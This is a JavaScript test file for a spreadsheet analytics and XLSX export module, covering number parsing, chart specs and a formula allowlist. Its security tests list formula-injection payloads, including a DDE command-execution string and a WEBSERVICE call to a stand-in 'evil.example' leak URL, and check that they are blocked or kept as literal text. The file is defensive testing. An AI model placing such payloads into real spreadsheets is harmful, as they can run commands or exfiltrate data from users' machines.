import { after, describe, it } from 'node:test';
import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import JSZip from 'jszip';

import {
  analyzeTable,
  applyTableTransform,
  buildChartSpec,
  formatMetricValue,
  isSummaryRow,
  parseNumber,
  parseNumericValue,
  parseTableInstruction,
  profileColumns,
  resolveColumnIndex,
  stripScaleFromHeader,
} from '../src/core/table-analytics.js';
import {
  colName,
  isSafeFormula,
  normalizeSafeFormula,
  readXlsx,
  SAFE_FORMULA_RE,
  writeXlsx,
} from '../src/main/office/sheet.js';
import { SheetStudioService } from '../src/main/office/sheet-studio.js';

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const TMP_DIRS = [];

function makeTmpDir(prefix = 'zhidian-sheet-studio-') {
  const d = fs.mkdtempSync(path.join(os.tmpdir(), prefix));
  TMP_DIRS.push(d);
  return d;
}

after(() => {
  for (const d of TMP_DIRS) {
    fs.rmSync(d, { recursive: true, force: true });
  }
});

function sha256(buf) {
  return crypto.createHash('sha256').update(buf).digest('hex');
}

const CANONICAL_HEADERS = ['科目', 'Q3(万元)', 'Q4(万元)', '同比变化'];
const CANONICAL_ROWS = [
  ['产品订阅', '128.5', '186.2', '+44.9%'],
  ['企业授权', '84.0', '119.8', '+42.6%'],
  ['云端算力成本', '-22.4', '-11.2', '-50.0%'],
  ['净利润', '190.1', '294.8', '+55.1%'],
];

describe('Track 2: Browser-Safety & Electron-Free Static Guards', () => {
  it('src/core/table-analytics.js has zero Node/Electron/Buffer/process/DOM references', () => {
    const src = fs.readFileSync(path.join(ROOT, 'src/core/table-analytics.js'), 'utf8');
    assert.equal(
      /from ['"](node:|electron)|\b(Buffer|process)\b|innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function/.test(src),
      false,
      'table-analytics.js must remain 100% browser-safe',
    );
  });

  it('sheet.js and sheet-studio.js have zero electron imports', () => {
    for (const rel of ['src/main/office/sheet.js', 'src/main/office/sheet-studio.js']) {
      const src = fs.readFileSync(path.join(ROOT, rel), 'utf8');
      assert.equal(/from ['"]electron|import\(['"]electron/.test(src), false, `${rel} must be Electron-free`);
    }
  });
});

describe('Track 2: CN/EN Financial Number Parsing', () => {
  it('parses currencies, CN/EN scale units, percentages, accounting negatives, Unicode minus, and formula objects', () => {
    assert.equal(parseNumber('128.5'), 128.5);
    assert.equal(parseNumber('-22.4'), -22.4);
    assert.equal(parseNumber(0), 0);
    assert.equal(Object.is(parseNumber(-0), 0), true);
    assert.equal(parseNumber('−15.5'), -15.5);
    assert.equal(parseNumber('(22.4)'), -22.4);
    assert.equal(parseNumber('（1,234.50）'), -1234.5);
    assert.equal(parseNumber('1,234,567.89'), 1234567.89);

    const rmb = parseNumericValue('¥128.5');
    assert.equal(rmb.value, 128.5);
    assert.equal(rmb.isCurrency, true);
    assert.equal(rmb.currency, '¥');

    const rmbWan = parseNumericValue('￥84万');
    assert.equal(rmbWan.value, 840000);
    assert.equal(rmbWan.rawNumber, 84);
    assert.equal(rmbWan.scale, 1e4);
    assert.equal(rmbWan.isCurrency, true);

    const wanYuan = parseNumericValue('12.5万元');
    assert.equal(wanYuan.value, 125000);
    assert.equal(wanYuan.scale, 1e4);
    assert.equal(wanYuan.isCurrency, true);

    assert.equal(parseNumber('$2,500'), 2500);
    assert.equal(parseNumber('$2.5M'), 2_500_000);
    assert.equal(parseNumber('1.2万'), 12_000);
    assert.equal(parseNumber('1.5亿'), 150_000_000);
    assert.equal(parseNumber('500千'), 500_000);

    const pctPos = parseNumericValue('+44.9%');
    assert.equal(pctPos.value, 44.9);
    assert.equal(pctPos.isPercent, true);

    const pctNeg = parseNumericValue('-50.0%');
    assert.equal(pctNeg.value, -50);
    assert.equal(pctNeg.isPercent, true);

    // Unwraps formula cell objects cleanly
    assert.equal(parseNumber({ formula: 'SUM(B2:B5)', value: 294.8 }), 294.8);
  });

  it('rejects leading-zero codes, long IDs, phones, dates, times, labels, and NaN/Infinity', () => {
    for (const bad of [
      '00123',
      '007',
      '110101199003071234',
      '+8613800138000',
      '0755-1234567',
      '2024-03-05',
      '2024/3/5',
      '2024年3月5日',
      '14:30:00',
      'Q4',
      '产品A1',
      '',
      '—',
      '-',
      NaN,
      Infinity,
    ]) {
      assert.equal(parseNumericValue(bad), null, `expected null for ${String(bad)}`);
    }
  });
});

describe('Track 2: Table Analysis, Deterministic Transforms & Pure-SVG Chart Spec', () => {
  it('analyzes canonical Q4 financial table: column profiles, KPIs, max-gain & max-drop anomalies, chart recommendation', () => {
    const analysis = analyzeTable(CANONICAL_HEADERS, CANONICAL_ROWS);
    assert.deepEqual(
      analysis.columns.map((c) => c.type),
      ['category', 'currency', 'currency', 'percent'],
    );
    assert.equal(analysis.columns[1].unit, '万元');
    assert.equal(analysis.columns[2].unit, '万元');
    assert.equal(analysis.recommendedChartType, 'bar');

    // KPIs include Net Profit 294.8 & +55.1%
    const profitKpi = analysis.kpis.find((k) => k.label.includes('净利润') && k.rawValue === 294.8);
    assert.ok(profitKpi, 'expected Net Profit 294.8 KPI');
    assert.equal(profitKpi.delta, '+55.1%');

    // Anomalies detect BOTH max-gain (+55.1%) AND max-drop (-50.0%)
    const gain = analysis.anomalies.find((a) => a.kind === 'max-gain');
    const drop = analysis.anomalies.find((a) => a.kind === 'max-drop');
    assert.ok(gain && gain.rowLabel === '净利润' && gain.value === 55.1);
    assert.ok(drop && drop.rowLabel === '云端算力成本' && drop.value === -50);

    // Time-series table recommends 'line'
    const tsAnalysis = analyzeTable(['月份', '销售额'], [
      ['1月', 100], ['2月', 120], ['3月', 140], ['4月', 165],
    ]);
    assert.equal(tsAnalysis.recommendedChartType, 'line');

    // Single positive composition column recommends 'donut'
    const compAnalysis = analyzeTable(['渠道', '占比份额'], [
      ['官网', 45], ['生态伙伴', 35], ['直销', 20],
    ]);
    assert.equal(compAnalysis.recommendedChartType, 'donut');
  });

  it('parses compound CN/EN NL instructions and applies immutable deterministic transforms', () => {
    const origCopy = CANONICAL_ROWS.map((r) => [...r]);
    const cols = profileColumns(CANONICAL_HEADERS, CANONICAL_ROWS);

    // Compound: sort desc + derive(Q4-Q3)
    const ops1 = parseTableInstruction('按 Q4 降序，新增增长额列(Q4-Q3)', CANONICAL_HEADERS, cols);
    assert.equal(ops1.length, 2);
    assert.equal(ops1[0].type, 'sort');
    assert.equal(ops1[0].colIndex, 2);
    assert.equal(ops1[0].direction, 'desc');
    assert.equal(ops1[1].type, 'derive');
    assert.equal(ops1[1].kind, 'diff');

    const t1 = applyTableTransform({ headers: CANONICAL_HEADERS, rows: CANONICAL_ROWS, chartType: 'bar' }, ops1);
    // Input untouched
    assert.deepEqual(CANONICAL_ROWS, origCopy);
    // Sorted order: 净利润 (294.8), 产品订阅 (186.2), 企业授权 (119.8), 云端算力成本 (-11.2)
    assert.deepEqual(t1.rows.map((r) => r[0]), ['净利润', '产品订阅', '企业授权', '云端算力成本']);
    // Exact derived Q4-Q3 values (zero float drift)
    assert.deepEqual(t1.rows.map((r) => r[4]), [104.7, 57.7, 35.8, 11.2]);
    assert.equal(t1.derivedCols[4].operator, '-');
    assert.equal(t1.derivedCols[4].leftColIndex, 2);
    assert.equal(t1.derivedCols[4].rightColIndex, 1);

    // Filter positive growth
    const opsPos = parseTableInstruction('只看正增长', CANONICAL_HEADERS, cols);
    const tPos = applyTableTransform({ headers: CANONICAL_HEADERS, rows: CANONICAL_ROWS }, opsPos);
    assert.equal(tPos.rows.length, 3);
    assert.ok(!tPos.rows.some((r) => r[0] === '云端算力成本'));

    // Filter > 45%
    const opsGt = parseTableInstruction('筛选增长>45%', CANONICAL_HEADERS, cols);
    const tGt = applyTableTransform({ headers: CANONICAL_HEADERS, rows: CANONICAL_ROWS }, opsGt);
    assert.equal(tGt.rows.length, 1);
    assert.equal(tGt.rows[0][0], '净利润');

    // Graceful handling of trailing export phrase
    const opsExp = parseTableInstruction('新增增长额列并导出公式 Excel', CANONICAL_HEADERS, cols);
    assert.equal(opsExp.length, 1);
    assert.equal(opsExp[0].type, 'derive');

    // Chart switches
    assert.equal(parseTableInstruction('切换折线图', CANONICAL_HEADERS, cols)[0].chartType, 'line');
    assert.equal(parseTableInstruction('占比环图', CANONICAL_HEADERS, cols)[0].chartType, 'donut');
  });

  it('builds finite pure-SVG chart specs for bar (negatives), line (single point), donut (single slice 360deg), and empty table', () => {
    // Bar with negative values
    const barSpec = buildChartSpec(CANONICAL_HEADERS, CANONICAL_ROWS, { type: 'bar' });
    assert.equal(barSpec.empty, false);
    assert.ok(barSpec.bars.length === 8); // 4 cats x 2 series
    const negBar = barSpec.bars.find((b) => b.negative);
    const posBar = barSpec.bars.find((b) => !b.negative);
    assert.ok(negBar && negBar.y >= barSpec.zeroY - 0.01);
    assert.ok(posBar && posBar.y < barSpec.zeroY);

    // Line chart valid M/L path
    const lineSpec = buildChartSpec(CANONICAL_HEADERS, CANONICAL_ROWS, { type: 'line' });
    assert.equal(lineSpec.lines.length, 2);
    assert.match(lineSpec.lines[0].pathD, /^M \d+(\.\d+)? \d+(\.\d+)? L /);

    // Single-point line (no NaN)
    const singleLine = buildChartSpec(['类别', '值'], [['唯一项', 42]], { type: 'line' });
    assert.equal(singleLine.empty, false);
    assert.ok(Number.isFinite(singleLine.lines[0].points[0].x));
    assert.ok(!singleLine.lines[0].pathD.includes('NaN'));

    // Multi-slice donut shares sum to 1.0
    const donutSpec = buildChartSpec(CANONICAL_HEADERS, CANONICAL_ROWS, { type: 'donut' });
    const shareSum = donutSpec.slices.reduce((a, s) => a + s.share, 0);
    assert.ok(Math.abs(shareSum - 1) < 1e-3);
    assert.ok(donutSpec.donutCenter && donutSpec.donutCenter.rOuter > donutSpec.donutCenter.rInner);

    // Single-slice donut splits 360deg into two 180deg A arcs (never collapses!)
    const singleDonut = buildChartSpec(['类别', '值'], [['独占项', 100]], { type: 'donut' });
    assert.equal(singleDonut.slices.length, 1);
    const arcCount = (singleDonut.slices[0].pathD.match(/\bA /g) || []).length;
    assert.equal(arcCount, 4, 'single-slice annulus must split outer & inner rings into two 180deg arcs each');

    // Empty / text-only table
    const emptySpec = buildChartSpec(['名称', '备注'], [['A', '无数字']], { type: 'bar' });
    assert.equal(emptySpec.empty, true);
    assert.deepEqual(emptySpec.bars, []);
  });
});

describe('Track 2: Safe Formula XLSX Security Invariant #4 & Trap T7 (sheet.js)', () => {
  it('writes valid allowlisted { formula, value } objects (numeric, t="str", uncached) with dual-parser agreement', async () => {
    assert.equal(colName(0), 'A');
    assert.equal(colName(26), 'AA');
    assert.equal(SAFE_FORMULA_RE.test('SUM(B2:B5)'), true);
    assert.equal(isSafeFormula('=AVERAGE(B2:B5)'), true);
    assert.equal(normalizeSafeFormula('=SUM(B2:B5)'), 'SUM(B2:B5)');
    assert.equal(isSafeFormula('ROUND(B6, 0)'), true);

    const buf = await writeXlsx([
      {
        name: '公式测试',
        rows: [
          ['项目', 'Q3', 'Q4', '增长额', '备注'],
          ['产品A', 100, 150, { formula: 'C2-B2', value: 50 }, '=SUM(A1:A9)'],
          ['产品B', 200, 260, { formula: 'C3-B3', value: 60 }, '=1+1'],
          ['危险字面量', 10, 20, { formula: 'C4-B4', value: 10 }, '=HYPERLINK("http://evil")'],
          ['DDE字面量', 10, 20, { formula: 'C5-B5', value: 10 }, '=CMD|"/C calc"!A0'],
          [
            '合计',
            { formula: 'SUM(B2:B5)', value: 320 },
            { formula: '=AVERAGE(C2:C5)', value: 112.5 },
            { formula: 'ROUND(D2, 2)', value: '+130.0元' },
            { formula: 'COUNT(A2:A5)' },
          ],
        ],
      },
    ]);

    const zip = await JSZip.loadAsync(buf);
    const xml = await zip.file('xl/worksheets/sheet1.xml').async('string');

    // Verify allowlisted formula XML tags exist
    assert.ok(xml.includes('<f>C2-B2</f><v>50</v>'));
    assert.ok(xml.includes('<f>SUM(B2:B5)</f><v>320</v>'));
    assert.ok(xml.includes('<f>AVERAGE(C2:C5)</f><v>112.5</v>'));
    assert.ok(xml.includes('t="str"><f>ROUND(D2, 2)</f><v>+130.0元</v>'));
    assert.ok(xml.includes('<f>COUNT(A2:A5)</f></c>'));

    // Trap T7: Plain string cells starting with '=' ALWAYS stay literal inlineStr (NEVER <f>)
    assert.ok(xml.includes('<c r="E2" t="inlineStr"><is><t>=SUM(A1:A9)</t></is></c>'));
    assert.ok(xml.includes('<c r="E3" t="inlineStr"><is><t>=1+1</t></is></c>'));
    assert.ok(xml.includes('<c r="E4" t="inlineStr"><is><t>=HYPERLINK("http://evil")</t></is></c>'));
    assert.ok(xml.includes('<c r="E5" t="inlineStr"><is><t>=CMD|"/C calc"!A0</t></is></c>'));

    // Dual-parser agreement invariant: plain:true === plain:false
    const fast = await readXlsx(buf, { plain: true });
    const dom = await readXlsx(buf, { plain: false });
    assert.deepEqual(fast, dom);
    assert.equal(fast[0].formulas, 8);
    assert.equal(fast[0].uncached, 1);
    assert.equal(fast[0].rows[5][1], '320');
    assert.equal(fast[0].rows[5][2], '112.5');
    assert.equal(fast[0].rows[5][3], '+130.0元');
    assert.equal(fast[0].rows[1][4], '=SUM(A1:A9)');
  });

  it('rejects all disallowed / malicious { formula } objects under Security Invariant #4', async () => {
    const malicious = [
      'HYPERLINK("http://evil")',
      '=HYPERLINK("http://evil","click")',
      'CMD|"/C calc"!A0',
      'WEBSERVICE("http://evil.example/leak")',
      'SUM(Sheet1!A1:A5)',
      '==SUM(A1:A5)',
      'SUM(A0:A5)',
      'SUM(A01:A5)',
      'SUM(A1:A5)+1',
      'IMPORTXML("http://x","/")',
      '',
      123,
      null,
    ];
    for (const badFormula of malicious) {
      await assert.rejects(
        () => writeXlsx([{ name: 'Bad', rows: [['A'], [{ formula: badFormula, value: 1 }]] }]),
        /安全白名单/,
        `expected rejection for formula: ${String(badFormula)}`,
      );
    }
  });
});

describe('Track 2: SheetStudioService Full Contract C Lifecycle & PPT Handoff', () => {
  it('opens real .xlsx and .csv, runs multi-turn transform + undo, exports themed formula .xlsx, and builds Contract B PPT slides', async () => {
    const dir = makeTmpDir('zhidian-sheet-svc-');

    // Create real .xlsx source via writeXlsx
    const srcXlsx = path.join(dir, '青禾季度财务报表.xlsx');
    const srcBuf = await writeXlsx([
      { name: '青禾季度财务报表', rows: [CANONICAL_HEADERS, ...CANONICAL_ROWS] },
    ]);
    fs.writeFileSync(srcXlsx, srcBuf);
    const srcHash = sha256(srcBuf);

    // Also create a real UTF-8 CSV source
    const srcCsv = path.join(dir, 'sales.csv');
    fs.writeFileSync(srcCsv, [CANONICAL_HEADERS.join(','), ...CANONICAL_ROWS.map((r) => r.join(','))].join('\n'), 'utf8');

    const svc = new SheetStudioService({ defaultOutputDir: dir });

    // Open CSV
    const openedCsv = await svc.open({ filePath: srcCsv });
    assert.equal(openedCsv.ok, true);
    assert.equal(openedCsv.rows.length, 4);

    // Open XLSX
    const opened = await svc.open({ filePath: srcXlsx });
    assert.equal(opened.ok, true);
    assert.equal(opened.name, '青禾季度财务报表');
    assert.equal(opened.headers.length, 4);
    assert.equal(opened.rows.length, 4);
    assert.ok(opened.kpis.length >= 2);
    assert.ok(opened.anomalies.length >= 2);
    assert.equal(opened.chartType, 'bar');
    assert.equal(opened.canUndo, false);

    // Turn 1: NL compound transform (sort desc + derive Q4-Q3)
    const t1 = await svc.transform({
      sessionId: opened.sessionId,
      instruction: '按 Q4 降序，新增增长额列(Q4-Q3)',
    });
    assert.equal(t1.ok, true);
    assert.equal(t1.headers.length, 5);
    assert.equal(t1.rows[0][0], '净利润');
    assert.equal(t1.rows[0][4], 104.7);
    assert.equal(t1.canUndo, true);

    // Turn 2: switch chart type to donut
    const t2 = await svc.transform({
      sessionId: opened.sessionId,
      op: { type: 'chartType', chartType: 'donut' },
    });
    assert.equal(t2.ok, true);
    assert.equal(t2.chartType, 'donut');
    assert.ok(t2.chartSpec.slices.length === 4);

    // PPT handoff while chartType === 'donut': must normalize 'donut' -> 'doughnut' with 1 non-negative series!
    const pptDonut = svc.toPptSlides({ sessionId: opened.sessionId });
    assert.equal(pptDonut.ok, true);
    assert.equal(pptDonut.sourceFile.kind, 'sheet');
    assert.equal(pptDonut.slides.length, 2);
    assert.equal(pptDonut.slides[0].layout, 'kpi-wall');
    assert.equal(pptDonut.slides[1].layout, 'chart');
    assert.equal(pptDonut.slides[1].chart.type, 'doughnut');
    assert.equal(pptDonut.slides[1].chart.series.length, 1);
    assert.ok(pptDonut.slides[1].chart.series[0].values.every((v) => v >= 0));

    // Undo restores chartType back to 'bar' while keeping Turn 1 derived column
    const undone = svc.undo({ sessionId: opened.sessionId });
    assert.equal(undone.ok, true);
    assert.equal(undone.chartType, 'bar');
    assert.equal(undone.headers.length, 5);

    // PPT handoff while chartType === 'bar': multi-series signed values preserved
    const pptBar = svc.toPptSlides({ sessionId: opened.sessionId });
    assert.equal(pptBar.ok, true);
    assert.equal(pptBar.slides[1].chart.type, 'bar');
    assert.ok(pptBar.slides[1].chart.series.length >= 2);
    assert.ok(pptBar.slides[1].chart.series.some((s) => s.values.some((v) => v < 0)));

    // Export themed formula .xlsx
    const exp1 = await svc.exportFormulaXlsx({
      sessionId: opened.sessionId,
      template: 'tech-dark',
      outputDir: dir,
    });
    assert.equal(exp1.ok, true);
    assert.ok(fs.existsSync(exp1.path));
    assert.equal(exp1.template, 'tech-dark');
    assert.ok(exp1.formulaCount >= 7); // 4 derived rows + 3 SUM + 3 AVERAGE + 1 KPI COUNT = 11
    assert.deepEqual(exp1.sheets, ['青禾季度财务报表', 'KPI摘要']);

    // Unzip & inspect real OOXML
    const outBuf = fs.readFileSync(exp1.path);
    const zip = await JSZip.loadAsync(outBuf);
    const sheet1Xml = await zip.file('xl/worksheets/sheet1.xml').async('string');
    const sheet2Xml = await zip.file('xl/worksheets/sheet2.xml').async('string');
    const stylesXml = await zip.file('xl/styles.xml').async('string');

    assert.ok(sheet1Xml.includes('<f>SUM('), 'sheet1 must contain SUM formula');
    assert.ok(sheet1Xml.includes('<f>AVERAGE('), 'sheet1 must contain AVERAGE formula');
    assert.ok(sheet1Xml.includes('<f>C2-B2</f>'), 'sheet1 must contain derived row formula C2-B2');
    assert.ok(sheet2Xml.includes('<f>COUNT('), 'KPI摘要 sheet must contain same-sheet COUNT formula');
    assert.ok(!sheet2Xml.includes('!'), 'KPI摘要 must NOT contain cross-sheet ! references');
    assert.ok(stylesXml.includes('FF0EA5E9'), 'styles.xml must include tech-dark accent FF0EA5E9');

    // Verify readXlsx round-trip with 0 uncached formulas and dual-parser equality
    const parsedFast = await readXlsx(outBuf, { plain: true });
    const parsedDom = await readXlsx(outBuf, { plain: false });
    assert.deepEqual(parsedFast, parsedDom);
    assert.equal(parsedFast.length, 2);
    assert.equal(parsedFast[1].name, 'KPI摘要');
    assert.ok(parsedFast[0].formulas >= 4);
    assert.equal(parsedFast[0].uncached, 0);
    assert.equal(parsedFast[1].formulas, 1);
    assert.equal(parsedFast[1].uncached, 0);

    // Source file untouched
    assert.equal(sha256(fs.readFileSync(srcXlsx)), srcHash);

    // Second export is collision-safe and does not overwrite first
    const exp2 = await svc.exportFormulaXlsx({ sessionId: opened.sessionId, outputDir: dir });
    assert.equal(exp2.ok, true);
    assert.notEqual(exp2.path, exp1.path);
    assert.ok(exp2.path.includes('(2).xlsx'));
  });

  it('returns clean { ok: false, error } for invalid sessionId, missing file, and empty CSV', async () => {
    const dir = makeTmpDir('zhidian-sheet-err-');
    const emptyCsv = path.join(dir, 'empty.csv');
    fs.writeFileSync(emptyCsv, '   \n', 'utf8');

    const svc = new SheetStudioService({ defaultOutputDir: dir });
    assert.equal((await svc.open({ filePath: path.join(dir, 'missing.xlsx') })).ok, false);
    assert.equal((await svc.open({ filePath: emptyCsv })).ok, false);
    assert.equal((await svc.transform({ sessionId: 'bad', instruction: '只看正增长' })).ok, false);
    assert.equal(svc.undo({ sessionId: 'bad' }).ok, false);
    assert.equal((await svc.exportFormulaXlsx({ sessionId: 'bad' })).ok, false);
    assert.equal(svc.toPptSlides({ sessionId: 'bad' }).ok, false);
  });
});

describe('Track 2: Iteration 2 Correctness, Security & Idempotency Regressions', () => {
  it('Item 1: isSummaryRow detects Chinese & English summary labels without false positives and re-open/re-export is 100% idempotent', async () => {
    for (const label of [
      '合计', '总计', '小计', '汇总', '总和', '均值', '平均', '平均值', '总计行', '合计行',
      '合计(万元)', '合计（元）', '合计：', '合计:', 'Total', 'Grand Total', 'Subtotal', 'Average', 'Summary',
    ]) {
      assert.equal(isSummaryRow([label, 300]), true, `expected isSummaryRow=true for "${label}"`);
    }
    for (const nonSummary of ['平均单价', '汇总报表', '总营收', '产品订阅', '合计成本', 'TotalCost']) {
      assert.equal(isSummaryRow([nonSummary, 300]), false, `expected isSummaryRow=false for "${nonSummary}"`);
    }

    const dir = makeTmpDir('zhidian-sheet-idempotent-');
    const srcXlsx = path.join(dir, 'biz.xlsx');
    fs.writeFileSync(srcXlsx, await writeXlsx([
      {
        name: '业务线',
        rows: [
          ['业务线', 'Q3(万元)', 'Q4(万元)'],
          ['企业订阅', 140, 180],
          ['AI 增值服务', 100, 150],
          ['硬件终端', 60, 76],
          ['定制实施', 20, 54],
        ],
      },
    ]));

    const svc = new SheetStudioService({ defaultOutputDir: dir });
    const o1 = await svc.open({ filePath: srcXlsx });
    assert.equal(o1.ok, true);
    const t1 = await svc.transform({ sessionId: o1.sessionId, instruction: '按 Q4 降序，新增增长额列(Q4-Q3)' });
    assert.equal(t1.ok, true);
    const exp1 = await svc.exportFormulaXlsx({ sessionId: o1.sessionId, outputDir: dir });
    assert.equal(exp1.ok, true);

    const parsed1 = await readXlsx(fs.readFileSync(exp1.path));
    // Re-open Export #1 and re-export -> MUST NOT double-sum or duplicate 合计/均值 rows!
    const o2 = await svc.open({ filePath: exp1.path });
    assert.equal(o2.ok, true);
    assert.deepEqual(
      o2.kpis.map((k) => [k.label, k.rawValue]),
      t1.kpis.map((k) => [k.label, k.rawValue]),
    );
    const exp2 = await svc.exportFormulaXlsx({ sessionId: o2.sessionId, outputDir: dir });
    assert.equal(exp2.ok, true);

    const parsed2 = await readXlsx(fs.readFileSync(exp2.path));
    assert.deepEqual(parsed2[0].rows, parsed1[0].rows, 're-open + re-export sheet1 rows must be 100% identical');
    const summaryRows = parsed2[0].rows.filter((r) => r[0] === '合计' || r[0] === '均值');
    assert.equal(summaryRows.length, 2, 'must have exactly one 合计 row and one 均值 row');
    const sumRow = parsed2[0].rows.find((r) => r[0] === '合计');
    const avgRow = parsed2[0].rows.find((r) => r[0] === '均值');
    assert.equal(sumRow[2], '460');
    assert.equal(avgRow[2], '115');
    assert.equal(sumRow[3], '140');
    assert.equal(avgRow[3], '35');
  });

  it('Item 2: eliminates 10,000x double-scaling across inline units, mixed units, redundant headers, derive, charts & KPI摘要', async () => {
    // 1. Uniform inline 万元 under plain header
    const a1 = analyzeTable(['科目', '金额'], [['产品A', '12.5万元'], ['产品B', '8.5万元']]);
    const kpi1 = a1.kpis.find((k) => k.id === 'sum-1');
    assert.equal(kpi1.rawValue, 210000);
    assert.equal(kpi1.value, '210,000 元');
    assert.ok(!kpi1.value.includes('万'), `KPI must never double-scale: ${kpi1.value}`);
    const ch1 = buildChartSpec(['科目', '金额'], [['产品A', '12.5万元'], ['产品B', '8.5万元']], { type: 'bar' });
    assert.deepEqual(ch1.bars.map((b) => b.label), ['125,000 元', '85,000 元']);

    // 2. Currency prefix + inline 万
    const a2 = analyzeTable(['项目', '金额'], [['A', '￥10万'], ['B', '￥-22.4万'], ['C', '￥50万']]);
    const kpi2 = a2.kpis.find((k) => k.id === 'sum-1');
    assert.equal(kpi2.rawValue, 376000);
    assert.equal(kpi2.value, '¥376,000');

    // 3. Mixed inline units (万 + 元) + KPI摘要 sheet export
    const dir = makeTmpDir('zhidian-sheet-scale-');
    const svc = new SheetStudioService({ defaultOutputDir: dir });
    const oMix = await svc.open({
      name: '区域收入',
      headers: ['项目', '收入'],
      rows: [['华东', '1.5万'], ['华南', '2.5万'], ['华北', '5000元']],
    });
    assert.equal(oMix.ok, true);
    assert.equal(oMix.kpis.find((k) => k.id === 'sum-1').value, '45,000 元');
    assert.equal(oMix.chartSpec.donutCenter.totalValue, '45,000 元');
    const oMixBar = await svc.transform({ sessionId: oMix.sessionId, op: { type: 'chartType', chartType: 'bar' } });
    assert.equal(oMixBar.chartSpec.bars[0].label, '15,000 元');
    const expMix = await svc.exportFormulaXlsx({ sessionId: oMix.sessionId, outputDir: dir });
    const parsedMix = await readXlsx(fs.readFileSync(expMix.path));
    const kpiRow = parsedMix[1].rows.find((r) => r[0] === '收入 合计');
    assert.equal(kpiRow[1], '45000');
    assert.equal(kpiRow[2], '元');
    assert.ok(!String(kpiRow[3]).includes('万'));

    // 4. Mixed units + derive column never appends stale '(万)'
    const tDerive = applyTableTransform(
      { headers: ['区域', 'Q3', 'Q4'], rows: [['华东', '10万', '15万'], ['华南', '5000', '2万']] },
      parseTableInstruction('新增增长额列(Q4-Q3)', ['区域', 'Q3', 'Q4']),
    );
    assert.equal(tDerive.headers[3], '增长额');
    assert.deepEqual(tDerive.rows.map((r) => r[3]), [50000, 15000]);

    // 5. Redundant header '(万元)' + inline '万元' cells -> stripped on KPI & exported header (idempotent on re-open!)
    const oRedundant = await svc.open({
      name: '冗余单位',
      headers: ['区域', '营收(万元)'],
      rows: [['华东', '12.5万元'], ['华南', '8.5万元']],
    });
    assert.equal(oRedundant.kpis.find((k) => k.id === 'sum-1').value, '210,000 元');
    const expRed = await svc.exportFormulaXlsx({ sessionId: oRedundant.sessionId, outputDir: dir });
    const parsedRed = await readXlsx(fs.readFileSync(expRed.path));
    assert.equal(parsedRed[0].rows[0][1], '营收(元)');
    const reopenRed = await svc.open({ filePath: expRed.path });
    assert.equal(reopenRed.kpis.find((k) => k.id === 'sum-1').value, '210,000 元');

    // 6. Unscaled plain cells under '(万元)' header preserved as-is
    const aPlain = analyzeTable(['科目', 'Q4(万元)'], [['产品A', '128.5'], ['产品B', '186.2']]);
    assert.equal(aPlain.columns[1].unit, '万元');
    assert.equal(aPlain.kpis.find((k) => k.id === 'sum-1').value, '314.7 万元');
  });

  it('Item 7: normalizeSafeFormula & writeXlsx reject control chars and Unicode whitespace inside formulas', async () => {
    const badWhitespace = [
      'A1\n+\nB1',
      'A1\r+\rB1',
      'A1\t+\tB1',
      'A1\u000b+\u000bB1',
      'A1\u000c+\u000cB1',
      'ROUND(A1,\u000b2)',
      'A1\u00a0+\u00a0B1',
      'A1\u3000+\u3000B1',
      'A1\ufeff+\ufeffB1',
      '\n=SUM(A1:A5)',
    ];
    for (const f of badWhitespace) {
      assert.equal(normalizeSafeFormula(f), null, `expected null for ${JSON.stringify(f)}`);
      assert.equal(isSafeFormula(f), false);
      await assert.rejects(
        () => writeXlsx([{ name: 'WS', rows: [['H'], [{ formula: f, value: 2 }]] }]),
        /安全白名单/,
      );
    }
    // Plain ASCII space remains valid
    assert.equal(normalizeSafeFormula('ROUND(A1, 2)'), 'ROUND(A1, 2)');
    assert.equal(normalizeSafeFormula('A1 + B1'), 'A1 + B1');
  });

  it('Item 10: blocks prototype property leaks in derive & clears stale derivedCols on pctChange overwrite', async () => {
    const dir = makeTmpDir('zhidian-sheet-proto-');
    const svc = new SheetStudioService({ defaultOutputDir: dir });
    const opened = await svc.open({
      name: '原型测试',
      headers: ['产品', 'Q3', 'Q4'],
      rows: [['A', 100, 150], ['B', 80, 100]],
    });

    // Prototype key 'toString' must be ignored cleanly (never leaking Function into formula export)
    const protoRes = await svc.transform({
      sessionId: opened.sessionId,
      op: { type: 'derive', kind: 'toString', leftColIndex: 2, rightColIndex: 1, name: 'ProtoLeak' },
    });
    assert.equal(protoRes.ok, true);
    assert.equal(protoRes.headers.length, 3);

    // Derive diff then overwrite same column name with pctChange -> stale '-' formula MUST be cleared!
    await svc.transform({
      sessionId: opened.sessionId,
      op: { type: 'derive', name: '变化', kind: 'diff', leftColIndex: 2, rightColIndex: 1 },
    });
    const pctRes = await svc.transform({
      sessionId: opened.sessionId,
      op: { type: 'derive', name: '变化', kind: 'pctChange', leftColIndex: 2, rightColIndex: 1 },
    });
    assert.equal(pctRes.ok, true);
    assert.equal(pctRes.rows[0][3], '+50%');

    const exp = await svc.exportFormulaXlsx({ sessionId: opened.sessionId, outputDir: dir });
    assert.equal(exp.ok, true);
    const zip = await JSZip.loadAsync(fs.readFileSync(exp.path));
    const xml = await zip.file('xl/worksheets/sheet1.xml').async('string');
    assert.ok(!xml.includes('<f>C2-B2</f>'), 'stale diff formula must be cleared after pctChange overwrite');
    assert.ok(xml.includes('+50%'));
  });

  it('Item 14: all-zero table avoids donut recommendation, marks donut spec empty, and downgrades PPT doughnut to bar', async () => {
    const headers = ['部门', '金额'];
    const rows = [['A', 0], ['B', 0], ['C', 0]];
    const analysis = analyzeTable(headers, rows);
    assert.equal(analysis.recommendedChartType, 'bar');

    const donutSpec = buildChartSpec(headers, rows, { type: 'donut' });
    assert.equal(donutSpec.empty, true);
    assert.deepEqual(donutSpec.slices, []);

    const svc = new SheetStudioService();
    const opened = await svc.open({ name: '全零表', headers, rows });
    assert.equal(opened.chartType, 'bar');
    await svc.transform({ sessionId: opened.sessionId, op: { type: 'chartType', chartType: 'donut' } });
    const ppt = svc.toPptSlides({ sessionId: opened.sessionId });
    assert.equal(ppt.ok, true);
    assert.equal(ppt.slides[1].layout, 'chart');
    assert.equal(ppt.slides[1].chart.type, 'bar');
  });

  it('Item 15: all-numeric table preserves 合计/均值 labels with shifted formulas idempotently & .get() accepts string or object', async () => {
    const dir = makeTmpDir('zhidian-sheet-allnum-');
